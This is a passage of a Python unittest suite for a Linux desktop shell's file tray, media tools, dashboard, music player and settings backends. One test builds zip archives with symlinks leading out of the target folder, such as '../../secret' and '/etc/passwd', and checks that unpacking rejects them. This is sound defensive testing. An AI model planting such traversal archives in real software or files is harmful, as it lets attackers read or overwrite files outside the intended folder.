        home = mock.patch.dict(os.environ, {"HOME": str(self.home), "XDG_CONFIG_HOME": str(self.home / ".config")})
        home.start()
        self.addCleanup(home.stop)
        media = load(REPO / "overlay/island-shelf/media_ops.py", "media_ops")
        other = mock.patch.dict(sys.modules, {"media_ops": media})
        other.start()
        self.addCleanup(other.stop)
        self.ops = load(REPO / "overlay/island-shelf/file_ops.py", "file_ops")

    def shelf(self, *paths):
        shelf = self.ops.FileOperations()
        shelf.items = [{"id": str(n), "path": str(path)} for n, path in enumerate(paths)]
        shelf.add = mock.Mock()
        return shelf

    def file(self, name, text="x"):
        path = self.home / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
        return path

    def test_rename_where_there_are_no_hard_links(self):
        one, two = self.file("a", "1"), self.file("b", "2")
        with mock.patch("os.link", side_effect=PermissionError), mock.patch("ctypes.CDLL", return_value=object()):
            self.assertRaises(ValueError, self.ops.rename_new, one, two)
            self.ops.rename_new(one, self.home / "c")
        self.assertEqual((two.read_text(), (self.home / "c").read_text(), one.exists()), ("2", "1", False))
        if sys.platform == "linux":
            self.assertRaises(FileExistsError, self.ops.rename_new, two, self.home / "c")

    def copy(self, shelf, sources):
        shelf.managed = lambda values: values
        return shelf.folder_copy([Path(p) for p in sources], {})

    def whole_shelf(self):
        """The tray program itself, with the modules that are not in the overlay left out."""
        def stub(*names, **more):
            return mock.Mock(**{name: type(name, (), {}) for name in names}, **more)
        stubs = {"file_ops": self.ops, "app_ops": stub("AppOperations"), "cleanup_ops": stub("CleanupOperations"),
                 "vault_ops": stub("VaultOperations"), "media_queue": stub("MediaQueue"), "transcribe_backend": mock.Mock(LANGUAGES=[]),
                 "breather": mock.Mock()}
        with mock.patch.dict(sys.modules, stubs):
            shelf = load(REPO / "overlay/island-shelf/backend.py", "shelf_backend").Shelf(self.home / "state")
        shelf.thumbnail = shelf.dimensions = shelf.text_preview = lambda *_: ""
        return shelf

    @unittest.skipIf(os.geteuid() == 0, "root may read everything")
    def test_a_folder_that_may_not_be_read_does_not_hide_the_others(self):
        shelf, closed = self.whole_shelf(), self.home / "closed"
        closed.mkdir()
        shelf.add([str(closed), str(self.file("note"))])
        closed.chmod(0)
        self.addCleanup(closed.chmod, 0o700)
        self.assertEqual(sorted((row["name"], row["count"]) for row in shelf.entries()), [("closed", 0), ("note", 0)])

    def test_what_the_shell_calls_a_name_that_is_not_utf8(self):
        shelf = self.whole_shelf()
        odd, twin = (os.fsdecode(os.fsencode(self.home) + name) for name in (b"/a\xf1o", b"/a\xf2o"))
        shelf.items = [{"id": "1", "path": odd, "pinned": False}]
        said = str(self.home / "a\ufffdo")
        self.assertEqual(shelf.known([said, "/other"]), [odd, "/other"])
        with mock.patch.object(Path, "exists", lambda _: True):
            self.assertEqual(shelf.managed([said]), [Path(odd)])
        shelf.items.append({"id": "2", "path": twin, "pinned": False})
        self.assertEqual(shelf.known([said, twin]), [said, twin])  # which of the two is not certain
        shelf.items.append({"id": "3", "path": said, "pinned": False})
        self.assertEqual(shelf.known([said]), [said])

    def test_a_full_tray_keeps_what_is_pinned(self):
        shelf = self.whole_shelf()
        shelf.add([str(self.file("pinned")), str(self.file("old"))])
        shelf.items[0]["pinned"] = True
        for part in range(2):
            shelf.add([str(self.file(f"many/{part}-{n}")) for n in range(150)])
        names = [Path(item["path"]).name for item in shelf.items]
        self.assertEqual((len(names), names[0], "old" in names, names[-1]), (256, "pinned", False, "1-149"))
        for item in shelf.items:
            item["pinned"] = True
        with self.assertRaisesRegex(ValueError, "full"):
            shelf.handle({"action": "add", "paths": [str(self.file("late"))]})

    def test_a_name_that_is_not_utf8(self):
        self.assertEqual(os.fsencode(self.whole_shelf().path("file:///tmp/a%F1o%C3%B1")), b"/tmp/a\xf1o\xc3\xb1")

    def test_an_archive_has_links_and_empty_folders(self):
        shelf = self.whole_shelf()
        self.file("box/deep/note")
        (self.home / "box/empty").mkdir()
        (self.home / "box/link").symlink_to("deep/note")
        shelf.add([str(self.home / "box")])
        with zipfile.ZipFile(shelf.archive([str(self.home / "box")])) as archive:
            self.assertEqual(sorted(archive.namelist()), ["box/deep/note", "box/empty/", "box/link"])
            self.assertEqual((archive.read("box/link"), stat.S_ISLNK(archive.getinfo("box/link").external_attr >> 16)), (b"deep/note", True))
            made = Path(archive.filename)
        shelf.managed = lambda values: [Path(v) for v in values]
        shelf.unpack([str(made)])
        link, = (p for p in made.parent.rglob("link"))
        self.assertEqual((link.is_symlink(), link.read_text()), (True, "x"))

    def test_an_archive_with_a_link_that_leads_out(self):
        for links in ({"box/link": "../../secret"}, {"link": "/etc/passwd"}, {"s/up": "..", "out": "s/up/../secret"}, {"s": ".", "s/s/s": "../../.."}):
            path = self.home / "bad.zip"
            with zipfile.ZipFile(path, "w") as archive:
                for name, leads in links.items():
                    link = zipfile.ZipInfo(name)
                    link.external_attr = (stat.S_IFLNK | 0o777) << 16
                    archive.writestr(link, leads)
            shelf = self.shelf(path)
            shelf.managed = lambda values: [Path(v) for v in values]
            with self.assertRaisesRegex((ValueError, OSError), "unsafe|exists"):
                shelf.unpack([str(path)])
            self.assertEqual([p.name for p in self.home.iterdir()], ["bad.zip"])

    @unittest.skipIf(os.geteuid() == 0, "root may read everything")
    def test_an_archive_that_would_not_be_whole_is_not_made(self):
        shelf = self.whole_shelf()
        closed = self.file("box/closed/note").parent
        shelf.add([str(self.home / "box")])
        closed.chmod(0)
        self.addCleanup(closed.chmod, 0o700)
        with self.assertRaisesRegex(ValueError, "Cannot read closed"):
            shelf.archive([str(self.home / "box")])
        self.assertEqual(list(self.home.rglob("*.zip")), [])

    def test_a_watched_folder_is_quiet_while_nothing_changes(self):
        shelf, folder = self.whole_shelf(), self.file("watched/one").parent
        shelf.add([str(folder)])
        shelf.handle({"action": "track", "paths": [str(folder)]})
        self.assertEqual(shelf.handle({"action": "scanTracked"}), {"type": "unchanged"})
        self.file("watched/two")
        self.assertEqual({row["name"] for row in shelf.handle({"action": "scanTracked"})["items"]}, {"watched", "two"})
        self.assertEqual(shelf.handle({"action": "scanTracked"}), {"type": "unchanged"})

    def test_clipboard_entries_that_spotlight_does_not_show(self):
        shelf, clips = self.whole_shelf(), ".cache/quickshell/spotlight_clip/"
        new, old, pinned, cleared, kept = (self.file(clips + name + ".txt", name) for name in ("new", "old", "pinned", "cleared", "kept"))
        for path, age in ((old, 3600), (pinned, 3600), (kept, 7200)):
            os.utime(path, (time.time() - age,) * 2)
        (shelf.root / "clipboard-meta.json").write_text(json.dumps({str(pinned): {"pinned": True}, str(cleared): {"hidden": True}, str(kept): {"pinned": True, "hidden": True}}))
        def shown(**options):
            self.file(".config/quickintosh/shell-config.json", json.dumps({"spotlight": {"clipboard": dict({"retentionMinutes": 30}, **options)}}))
            return [row["text"] for row in shelf.clipboard()]
        self.assertEqual((shown(), shown(retentionMinutes=480), shown(enableText=False), shown(enabled=False)),
                         (["pinned", "kept", "new"], ["pinned", "kept", "new", "old"], [], []))

    def test_clearing_the_clipboard_keeps_what_was_promised(self):
        """components/ClipboardClear.qml: "Pinned items and favorites stay in the Island.\""""
        self.assertIn("Pinned items and favorites stay in the Island.", (REPO / "overlay/assets/i18n/en.json").read_text(encoding="utf-8"))
        shelf, clips = self.whole_shelf(), ".cache/quickshell/spotlight_clip/"
        for name in ("plain", "pinned", "favorite"):
            self.file(clips + name + ".txt", name)
        folder = Path.home() / clips
        (shelf.root / "clipboard-meta.json").write_text(json.dumps({str(folder / "pinned.txt"): {"pinned": True}, str(folder / "favorite.txt"): {"favorite": True}}))
        store = load(REPO / "overlay/tools/clipboard-history.py", "clipboard_history").Store(Path.home())
        store.meta = shelf.root / "clipboard-meta.json"  # one folder for both, as when installed
        store.execute("clear")
        self.assertFalse((folder / "plain.txt").exists())
        self.assertEqual([row["text"] for row in shelf.clipboard()], ["pinned", "favorite"])

    @unittest.skipUnless(importlib.util.find_spec("PIL"), "no Pillow")
    def test_photos_and_videos_together(self):
        photo, video = self.file("a.png"), self.file("b.mp4")
        shelf, seen = self.shelf(photo, video), []
        shelf.managed = lambda values: [Path(v) for v in values]
        shelf.video_transform = lambda paths, event: seen.append(([p.name for p in paths], event["format"])) or ["video"]
        with mock.patch("PIL.Image.open", side_effect=lambda path: seen.append(path.name) or (_ for _ in ()).throw(ValueError("photo"))):
            with self.assertRaisesRegex(ValueError, "photo"):
                shelf.transform({"paths": [str(photo), str(video)], "operation": "compress", "format": "webp"})
        self.assertEqual(seen, ["a.png"])  # before minutes of video

    @unittest.skipUnless(importlib.util.find_spec("PIL"), "no Pillow")
    def test_grey_with_16_bits(self):
        from PIL import Image
        grey = Image.new("I;16", (2, 1))
        grey.putpixel((0, 0), 32896)
        grey.putpixel((1, 0), 65535)
        made = self.ops.opaque(grey)
        self.assertEqual([made.getpixel((x, 0)) for x in (0, 1)], [(128,) * 3, (255,) * 3])

    def test_a_video_with_odd_sides(self):
        film, run = self.file("film.webm"), []
        shelf = self.shelf(film)
        def ffmpeg(command, **_):
            run.append(command)
            raise subprocess.CalledProcessError(187, command, stderr=b"one\nwidth not divisible by 2\n")
        with mock.patch("subprocess.check_output", return_value=b'{"streams": [{"codec_type": "video"}], "format": {"duration": "3"}}'), \
                mock.patch("subprocess.run", ffmpeg), self.assertRaisesRegex(ValueError, "^Cannot convert film.webm: width not divisible by 2$"):
            shelf.video_transform([film], {"operation": "compress"})
        self.assertIn("scale=trunc(iw/2)*2:trunc(ih/2)*2", run[0])
        self.assertEqual([p.name for p in self.home.rglob("film*")], ["film.webm"])

    def test_an_archive_of_a_file_from_before_1980(self):
        shelf, old = self.whole_shelf(), self.file("old")
        os.utime(old, (0, 0))
        shelf.add([str(old)])
        shelf.archive([str(old)])
        made, = self.home.rglob("*.zip")
        with zipfile.ZipFile(made) as archive:
            self.assertEqual(archive.namelist(), ["old"])

    def test_a_watched_folder_of_any_size(self):
        shelf, folder = self.whole_shelf(), self.file("watched/.hidden").parent
        for number in range(2100):
            (folder / str(number)).touch()
        shelf.add([str(folder)])
        shelf.handle({"action": "track", "paths": [str(folder)]})
        shelf.handle({"action": "scanTracked"})
        self.assertEqual(len(shelf.items), 1)
        (folder / "new").touch()
        shelf.handle({"action": "scanTracked"})
        self.assertEqual([Path(item["path"]).name for item in shelf.items], ["watched", "new"])
        self.assertFalse(any("seen" in row for row in shelf.entries()))
        shelf.items[0]["seen"] = shelf.items[0]["seen"][:2048]  # as 0.7.17 left it
        del shelf.items[0]["whole"]
        shelf.handle({"action": "scanTracked"})
        self.assertEqual((len(shelf.items), len(shelf.items[0]["seen"])), (2, 2101))
        self.assertEqual(len(json.loads((self.home / "state/tray.json").read_text())[0]["seen"]), 2101)

    @unittest.skipUnless(importlib.util.find_spec("PIL"), "no Pillow")
    def test_a_smaller_picture_looks_the_same(self):
        from PIL import Image
        def made(name, **event):
            shelf = self.shelf()
            shelf.managed = lambda paths: paths
            out, = shelf.transform(dict({"paths": [self.home / name]}, **event))
            with Image.open(out) as image:
                image.load()
                return image
        clear = Image.new("P", (4, 4), 0)
        clear.putpalette([255, 0, 0, 0, 0, 255])
        clear.putpixel((0, 0), 1)
        clear.save(self.home / "p.png", transparency=0)
        self.assertEqual([made("p.png").convert("RGBA").getpixel(at) for at in ((0, 0), (1, 1))], [(0, 0, 255, 255), (255, 0, 0, 0)])
        self.assertGreater(min(made("p.png", format="jpeg").getpixel((3, 3))), 200)
        rgb, grey, ink = (bytes(16) + kind + bytes(200) for kind in (b"RGB ", b"GRAY", b"CMYK"))
        for name, mode, profile, kept in (("a.jpg", "RGB", rgb, True), ("g.jpg", "L", grey, False), ("c.jpg", "CMYK", ink, False)):
            Image.new(mode, (4, 4)).save(self.home / name, icc_profile=profile, comment=b"secret")
            image = made(name)
            self.assertEqual((image.info.get("icc_profile") == profile, "comment" in image.info), (kept, False), name)
        self.assertEqual(made("g.jpg", format="png").info.get("icc_profile"), grey)
        self.assertEqual(made("c.jpg", format="png").mode, "RGB")

    def test_a_renamed_watched_folder_has_no_new_files(self):
        shelf, inside = self.whole_shelf(), self.file("watched/one")
        shelf.add([str(inside.parent)])
        shelf.items[0].update(tracked=True, seen=[str(inside)])
        shelf.rename([str(inside.parent)], "other")
        self.assertEqual(shelf.items[0]["seen"], [str(self.home / "other/one")])

    def test_a_damaged_list_of_licenses_is_kept(self):
        with mock.patch.dict(sys.modules, file_ops=self.ops):
            tools = load(REPO / "overlay/island-shelf/dashboard_tools.py", "dashboard_tools").DashboardTools(self.home / "tools")
            damaged = self.file("tools/preferences.json", '{"keys": [{"id"')
            self.assertEqual((tools.load(), damaged.exists()), ({}, True))  # reading changes nothing
            tools.mutate(lambda data: data.update(keys=[]))
        self.assertEqual(json.loads(damaged.read_text()), {"keys": []})
        self.assertEqual((self.home / "tools/preferences.json.broken").read_text(), '{"keys": [{"id"')

    def test_a_wrong_price_says_so_and_a_copied_key_can_be_pasted(self):
        with mock.patch.dict(sys.modules, file_ops=self.ops):
            module = load(REPO / "overlay/island-shelf/dashboard_tools.py", "dashboard_tools")
        event = {"tool": "keys", "action": "saveLicense", "name": "App", "credential": "K", "paid": "12,50"}
        answer = io.StringIO()
        with mock.patch.object(module.sys, "stdin", io.StringIO(json.dumps(event) + "\n")), mock.patch.object(module.sys, "stdout", answer), \
                mock.patch.object(module.Path, "home", return_value=self.home):
            module.main()
        self.assertEqual(json.loads(answer.getvalue()), {"error": "Enter a valid price."})
        tools = module.DashboardTools(self.home / "tools")
        tools.save({"keys": [{"id": "a" * 32, "name": "mine"}]})
        ran = mock.Mock(side_effect=lambda command, **_k: mock.Mock(returncode=int("--sensitive" in command)))  # an older wl-copy
        with mock.patch.object(tools, "secret", return_value="K"), mock.patch.object(module.shutil, "which", return_value="wl-copy"), \
                mock.patch.object(module.subprocess, "run", ran):
            tools.licenses({"action": "copyLicense", "id": "a" * 32})
        self.assertEqual([("--sensitive" in call.args[0], "--paste-once" in call.args[0], call.kwargs["input"], call.kwargs["stderr"])
                          for call in ran.call_args_list], [(True, False, "K", subprocess.DEVNULL), (False, False, "K", subprocess.DEVNULL)])

    def test_converted_sales_have_cents(self):
        with mock.patch.dict(sys.modules, file_ops=self.ops):
            module = load(REPO / "overlay/island-shelf/dashboard_tools.py", "dashboard_tools")
        tools = module.DashboardTools(self.home / "tools")
        charge = {"id": "a", "type": "charge", "created": int(time.time()) - 2, "currency": "eur", "amount": 1999, "fee": 88}

        def get(url, headers=None):
            return {"data": [charge], "has_more": False} if "stripe" in url else [{"base": "USD", "quote": "EUR", "rate": 0.92, "date": "2026-12-30"}]
        tools.save({"sales": {"providers": ["stripe"], "convertCurrency": True, "currency": "USD"}})
        with mock.patch.object(tools, "secret", return_value="K"), mock.patch.object(tools, "get", get):
            sales = tools.sales()
        for chart in sales["charts"]:
            del chart["elapsedHours"]  # the time of day: between 21 and 22 o'clock it looked like an amount
        shown = json.dumps(sales)
        self.assertIn("21.73", shown)
        self.assertNotRegex(shown, r"21\.\d{3}")

    def test_a_song_of_a_long_list_brings_the_rest_of_it(self):
        self.addCleanup(sys.path.remove, str(self.home))
        sys.path.insert(0, str(self.home))
        library = mock.Mock(MusicError=type("MusicError", (ValueError,), {}))
        songs = [{"id": f"s{n}", "seconds": 1.0} for n in range(250)]
        asked = []

        def query(db, view, batch):
            asked.append(view["view"])
            if view["view"] == "gone":
                raise library.MusicError("command")
            return {"items": songs[view["start"]:view["start"] + batch]}
        library.query = query
        library.by_id = lambda db, key: next(song for song in songs if song["id"] == key)
        with mock.patch.dict(sys.modules, {"gi": mock.Mock(), "gi.repository": mock.Mock(), "music_library": library, "music_mpris": mock.Mock()}):
            module = load(REPO / "overlay/tahoedock/music_player.py", "music_player")
        player = module.Playback.__new__(module.Playback)
        player.db, player.queue, player.original, player.preferences, player.load = None, [], [], {"shuffle": False}, mock.Mock()

        def play(shown, start, view="all"):
            player.action({"op": "play", "ids": [f"s{n}" for n in shown], "view": {"view": view, "start": start}})
            return [int(song["id"][1:]) for song in player.queue]
        self.assertEqual(play([45, 46], 45), list(range(45, 245)))
        self.assertEqual(play([240, 241], 240), [*range(240, 250), *range(190)])
        self.assertEqual(play([3, 4], 9), [3, 4], "the list has changed")
        self.assertEqual(play([3, 4], 3, "gone"), [3, 4])
        player.action({"op": "play", "ids": ["s7"]})
        self.assertEqual([song["id"] for song in player.queue], ["s7"])
        player.preferences["shuffle"] = True
        for _ in range(5):
            self.assertEqual(play(range(9), 0)[0], 0, "the chosen song is the first with shuffle too")
            self.assertEqual(player.load.call_args.args[0], player.queue[0]["handle"])

    def music(self, tags):
        """The music library on a new database, with these tags in place of what mutagen reads."""
        class File(dict):
            info, tags, pictures = mock.Mock(length=100), {}, []
        mutagen = mock.Mock(MutagenError=type("MutagenError", (Exception,), {}), File=lambda path, easy=False: File(tags.get(Path(path).name, {})))
        image = mock.Mock(DecompressionBombError=type("Bomb", (Exception,), {}))
        fake = mock.patch.dict(sys.modules, {"mutagen": mutagen, "PIL": mock.Mock(Image=image), "gi": mock.Mock(), "gi.repository": mock.Mock(), "music_mpris": mock.Mock()})
        places = mock.patch.dict(os.environ, {"XDG_STATE_HOME": str(self.home / "state"), "XDG_CACHE_HOME": str(self.home / "cache")})
        for patch in (fake, places):
            patch.start()
            self.addCleanup(patch.stop)
        library = load(REPO / "overlay/tahoedock/music_library.py", "music_library")
        sys.modules["music_library"] = library
        folder = self.home.resolve() / "songs"
        folder.mkdir()
        for name in tags:
            (folder / name).write_bytes(b"x")
        return library, folder

    def test_songs_with_any_name(self):
        library, folder = self.music({"plain.mp3": {}, "宇多田\u3000First\u3000Love.mp3": {}, "Two\u00a0words.mp3": {}})
        wide = folder / "M\u3000x"
        wide.mkdir()
        (wide / "a.mp3").write_bytes(b"x")
        db = library.database()
        self.addCleanup(db.close)
        names = library.local_paths
        library.local_paths = lambda where: [*names(where), folder / "caf\udce9.mp3"]
        done = library.import_music(db, str(folder))
        self.assertEqual((done["added"], done["skipped"]), (4, 1), "a name that is not text costs only that song")
        library.local_paths = names
        self.assertEqual(library.import_music(db, str(wide))["added"], 1)
        self.assertEqual({row["title"] for row in library.query(db, {})["items"]}, {"plain", "宇多田 First Love", "Two words", "a"})
        with self.assertRaises(library.MusicError):
            library.import_music(db, str(folder / "a\nb"))

    def test_an_album_stays_together(self):
        tags = {f"hit{n}.mp3": {"title": [f"hit {n}"], "artist": [f"singer {9 - n}"], "album": ["Hits"], "albumartist": ["Various"], "tracknumber": [f"{n}/3"]} for n in (1, 2, 3)}
        tags |= {f"d{disc}{n}.mp3": {"title": [f"{disc}-{n}"], "artist": ["Band"], "album": ["Double"], "discnumber": [f"{disc}/2"], "tracknumber": [str(n)]} for disc in (1, 2) for n in (1, 2)}
        tags["own.mp3"] = {"title": ["own"], "artist": ["singer 6"], "album": ["Hits"]}  # and an album of the same name
        library, folder = self.music(tags)
        import sqlite3
        library.state().joinpath("library.sqlite").unlink(missing_ok=True)
        old = sqlite3.connect(library.state() / "library.sqlite")  # as 0.7.20 left it
        old.executescript(library.SCHEMA.replace(",\n owner TEXT NOT NULL DEFAULT ''", ""))
        old.execute("INSERT INTO songs VALUES ('x','/gone.mp3','local','t','a','b',1,1,'',77,'t a b',0,0,0,1)")
        old.commit()
        old.close()
        db = library.database()
        self.addCleanup(db.close)
        self.assertEqual(db.execute("SELECT stamp FROM songs").fetchone()[0], 0, "songs from before are read again")
        library.import_music(db, str(folder))
        library.database().close()
        self.assertGreater(db.execute("SELECT count(*) FROM songs WHERE stamp!=0").fetchone()[0], 6, "but only once")
        albums = [(row["album"], row["artist"], row["size"]) for row in library.query(db, {"view": "albums"})["items"]]
        self.assertCountEqual([album for album in albums if album[0] != "b"], [("Double", "Band", 4), ("Hits", "Various", 3), ("Hits", "singer 6", 1)])
        titles = lambda label, artist: [row["title"] for row in library.query(db, {"view": "album", "label": label, "artist": artist})["items"]]
        for artist in ("Various", "singer 7"):
            self.assertEqual(titles("Hits", artist), ["hit 1", "hit 2", "hit 3"])
        self.assertEqual(titles("Double", "Band"), ["1-1", "1-2", "2-1", "2-2"])
        by_name = {row["title"]: row["owner"] for row in library.query(db, {})["items"]}
        self.assertEqual((by_name["hit 3"], by_name["own"]), ("Various", "singer 6"), "a song knows its album")
        self.assertEqual((titles("Hits", "Band"), titles("Hits", "singer 6")), ([], ["own"]))

    def test_a_song_that_is_gone_does_not_stop_the_music(self):
        library, folder = self.music({f"{n}.mp3": {"title": [str(n)]} for n in range(4)})
        db = library.database()
        self.addCleanup(db.close)
        library.import_music(db, str(folder))
        module = load(REPO / "overlay/tahoedock/music_player.py", "music_player")
        player = module.Playback(db, mock.Mock())
        player.process, player.command = mock.Mock(), mock.Mock()
        ids = [row["id"] for row in db.execute("SELECT id FROM songs ORDER BY title")]
        player.insert(ids, "play")
        player.event({"event": "file-loaded"})
        (folder / "1.mp3").unlink()
        player.event({"event": "end-file", "reason": "eof"})
        self.assertEqual((player.index, player.pending, player.error), (2, True, ""))
        player.event({"event": "end-file", "reason": "error"})  # and one that is damaged
        self.assertEqual((player.index, player.pending), (3, True))
        player.event({"event": "file-loaded"})
        self.assertEqual(player.status, "Playing")
        # A song that was asked for says so.
        with self.assertRaises(library.MusicError):
            player.action({"op": "jump", "handle": player.queue[1]["handle"]})
        self.assertEqual((player.index, player.pending), (1, False))
        # And with nothing left to play it ends, on repeat too.
        player.preferences["loop"] = "Playlist"
        player.load(player.queue[0]["handle"])
        player.event({"event": "file-loaded"})
        for n in (0, 2, 3):
            (folder / f"{n}.mp3").unlink()
        player.event({"event": "end-file", "reason": "eof"})
        self.assertEqual((player.status, player.pending, player.error), ("Stopped", False, "missing"))

    def test_secrets_of_cloud_drives_are_not_shown(self):
        cloud = load(REPO / "overlay/settingsapp/cloud.py", "cloud_drives")
        hidden = [("secret_access_key", True), ("key", True), ("api_key", True), ("bearer_token", True), ("access_grant", True), ("sas_url", True), ("private_key", True), ("pass", False)]
        for name, sensitive in hidden:
            view = cloud.option_view({"Name": name, "Sensitive": sensitive, "IsPassword": name == "pass", "Default": "x"})
            self.assertEqual((view["secret"], view["default"]), (True, ""), name)
        for name in ("access_key_id", "account", "user", "key_file"):
            self.assertFalse(cloud.option_view({"Name": name, "Sensitive": True})["secret"], name)

    def test_the_hotspot_password_is_not_on_the_command_line(self):
        hotspot = load(REPO / "overlay/services/hotspot.py", "hotspot")
        with mock.patch.object(hotspot, "configure", return_value={}) as configure, contextlib.redirect_stdout(io.StringIO()), \
                mock.patch.dict(os.environ, QI_HOTSPOT_CHANGES='{"password": "correct horse"}'):
            hotspot.main(["hotspot.py", "set"])
            self.assertNotIn("QI_HOTSPOT_CHANGES", os.environ, "nor do nmcli and the others get it")
            hotspot.main(["hotspot.py", "set"])
        self.assertEqual([call.args[0] for call in configure.call_args_list], [{"password": "correct horse"}, None])
        self.assertNotIn("JSON.stringify(changes)])", (REPO / "overlay/services/Hotspot.qml").read_text())

    def test_results_of_tools_are_not_prompts(self):
        usage = load(REPO / "overlay/island-shelf/ai_usage.py", "ai_usage")
        stamp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - 60))
        lines = [{"type": "user", "timestamp": stamp, "message": {"role": "user", "content": "fix the bug"}},
                 {"type": "user", "timestamp": stamp, "message": {"role": "user", "content": None}}]
        for n in range(3):
            lines += [{"type": "assistant", "timestamp": stamp, "message": {"id": f"m{n}", "role": "assistant", "content": [{"type": "tool_use", "id": f"t{n}", "name": "Bash", "input": {}}]}},
                      {"type": "user", "timestamp": stamp, "message": {"role": "user", "content": [{"type": "tool_result", "tool_use_id": f"t{n}", "content": "ok"}]}}]
        self.file(".claude/projects/p/s.jsonl", "\n".join(map(json.dumps, lines)))
        rows = {row["title"]: str(row["value"]) for row in usage.scan(self.home)["rows"]}
        self.assertEqual((rows["Prompts"], rows["Tool calls"]), ("1", "3"))

    def test_a_file_dialog_does_not_send_its_app_to_the_rail(self):
        windows = json.dumps([{"address": "0xa", "class": "org.gimp", "workspace": {"id": 1, "name": "1"}},
                              {"address": "0xb", "class": "org.quickintosh.Finder.FileChooser", "workspace": {"id": 1, "name": "1"}}])
        rows = js("StageModel.js", f"groups({windows}, 1, {{}}, false, ['0xb', '0xa']).map(row => row.key)", folder=REPO / "overlay/workspaceoverview")
        self.assertEqual(rows, ["0xa"])
        for space, name in (1, "1"), (-98, "special:qistage_1"):  # and with a link it goes and comes back with its app
            parked = json.dumps([dict(window, workspace={"id": space, "name": name}) for window in json.loads(windows)])
            rows = js("StageModel.js", f"groups({parked}, 1, {{'0xb': '0xa'}}, false, []).map(row => row.windows.length)", folder=REPO / "overlay/workspaceoverview")
            self.assertEqual(rows, [2])

    def test_stocks_and_sales_say_what_is_wrong(self):
        with mock.patch.dict(sys.modules, file_ops=self.ops):
            module = load(REPO / "overlay/island-shelf/dashboard_tools.py", "dashboard_tools")
        tools = module.DashboardTools(self.home / "tools")
        tools.save({"stocks": {"symbols": ["IBM"]}, "sales": {"providers": ["stripe"]}})
        asked = [({"tool": "stocks", "action": "saveAlert", "symbol": "IBM", "mode": "above", "threshold": "x"}, "Choose a valid threshold."),
                 ({"tool": "sales"}, "Configure this connection before refreshing.")]
        for event, answer in asked:
            out = io.StringIO()
            with mock.patch.object(module, "DashboardTools", return_value=tools), mock.patch.object(tools, "secret", return_value=""), \
                    mock.patch.object(sys, "stdin", io.StringIO(json.dumps(event))), contextlib.redirect_stdout(out):
                module.main()
            self.assertEqual(json.loads(out.getvalue()), {"error": answer})

    def test_licenses_saved_at_the_same_time(self):
        with mock.patch.dict(sys.modules, file_ops=self.ops):
            tools = load(REPO / "overlay/island-shelf/dashboard_tools.py", "dashboard_tools").DashboardTools(self.home / "tools")
            tools.save({"keys": []})

            def meanwhile(*_a, **_k):  # another change, while the keyring answers
                tools.save({"keys": [{"id": "b" * 32, "name": "other"}], "planeState": {}})
            with mock.patch.object(tools, "secret", meanwhile):
                tools.licenses({"action": "saveLicense", "id": "a" * 32, "name": "mine", "credential": "x"})
            self.assertEqual([item["name"] for item in tools.load()["keys"]], ["other", "mine"])

    def test_a_folder_copy_that_fails_leaves_nothing(self):
        good, link = self.file("in/good"), self.home / "in/link"
        link.symlink_to(good)
        self.assertRaises(ValueError, self.copy, self.shelf(), [good, link])
        self.assertFalse((self.home / "Downloads").exists())
        (self.home / "Downloads").mkdir()
        self.assertRaises(ValueError, self.copy, self.shelf(), [self.home])
        self.file("many/a"), self.file("many/b")
        with mock.patch("shutil.copystat", side_effect=OSError("full")):
            self.assertRaises(Exception, self.copy, self.shelf(), [self.home / "many", good])
        self.assertEqual(list((self.home / "Downloads").iterdir()), [])
        shelf = self.shelf()
        self.copy(shelf, [self.home / "many", good])
        made = next((self.home / "Downloads").iterdir())
        self.assertEqual(sorted(str(p.relative_to(made)) for p in made.rglob("*")), ["good", "many", "many/a", "many/b"])

    def test_downloads_have_the_name_of_the_system(self):
        (self.home / ".config").mkdir(exist_ok=True)
        (self.home / ".config/user-dirs.dirs").write_text('XDG_DOWNLOAD_DIR="$HOME/Descargas"\n')
        self.copy(self.shelf(), [self.file("in/good")])
        self.assertEqual(len(list((self.home / "Descargas").iterdir())), 1)
        self.assertFalse((self.home / "Downloads").exists())
        (self.home / ".config/user-dirs.dirs").write_text('XDG_DOWNLOAD_DIR="$HOME//Bajadas/"\n')
        self.assertEqual(self.ops.downloads(), self.home / "Bajadas")

    def test_a_note_keeps_its_line_endings_and_permissions(self):
        vault = load(REPO / "overlay/island-shelf/vault_ops.py", "vault_ops").VaultOperations()
        vault.root = self.home
        folder = self.home / "vault"
        folder.mkdir()
        (self.home / "vault.json").write_text(json.dumps({"path": str(folder)}))
        note = folder / "a.md"
        note.write_bytes(b"one\r\ntwo\r\n")
        note.chmod(0o664)
        read = vault.vault({"action": "vaultRead", "name": "a.md"})
        self.assertEqual(read["text"], "one\ntwo\n")
        vault.vault({"action": "vaultSave", "name": "a.md", "text": "one\n2\n", "modified": read["modified"]})
        self.assertEqual((note.read_bytes(), note.stat().st_mode & 0o777), (b"one\r\n2\r\n", 0o664))
        vault.vault({"action": "vaultSave", "name": "b.md", "text": "new\n"})
        self.assertEqual(((folder / "b.md").read_bytes(), (folder / "b.md").stat().st_mode & 0o777), (b"new\n", 0o644))


class SettingsBackend(unittest.TestCase):
    """settingsapp/backend.py with a compositor and an audio server made up here."""
    def setUp(self):
        self.home = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.home, True)
        self.cursor, glass = mock.Mock(), mock.Mock(OPTIONS={}, PREFIX="qi-glass:")
        glass.apply.return_value = None
        modules = mock.patch.dict(sys.modules, {"cursor_settings": self.cursor, "native_glass": glass, "system_updates": mock.Mock(), "printing": mock.Mock()})
        modules.start()
        self.addCleanup(modules.stop)
        home = mock.patch.dict(os.environ, {"HOME": str(self.home), "HYPRLAND_INSTANCE_SIGNATURE": "test"})
        home.start()
        self.addCleanup(home.stop)
        fields = mock.patch.object(Path, "read_text", lambda path, *a, _read=Path.read_text, **k: "{}" if path.name == "hyprimate-settings.json" else _read(path, *a, **k))
        with fields:  # upstream's, not in the overlay
            sys.modules["compositor_policy"] = load(REPO / "overlay/settingsapp/compositor_policy.py", "compositor_policy")
        self.backend = load(REPO / "overlay/settingsapp/backend.py", "settings_backend")
        sys.modules["settings_backend"] = self.backend
        self.backend.STATE = self.home / "state"

    def test_a_network_that_does_not_answer_holds_up_nothing_else(self):
        import threading
        told, go = [], threading.Event()
        self.addCleanup(go.set)
        def run(args, timeout=8, check=True):
            if args[0] == "nmcli":
                go.wait(5)
                raise subprocess.TimeoutExpired(args, timeout)
        def emit(value):
            told.append((value["type"], value.get("name"), value.get("message", "")))
            if value.get("name") == "printer-x":
                go.set()
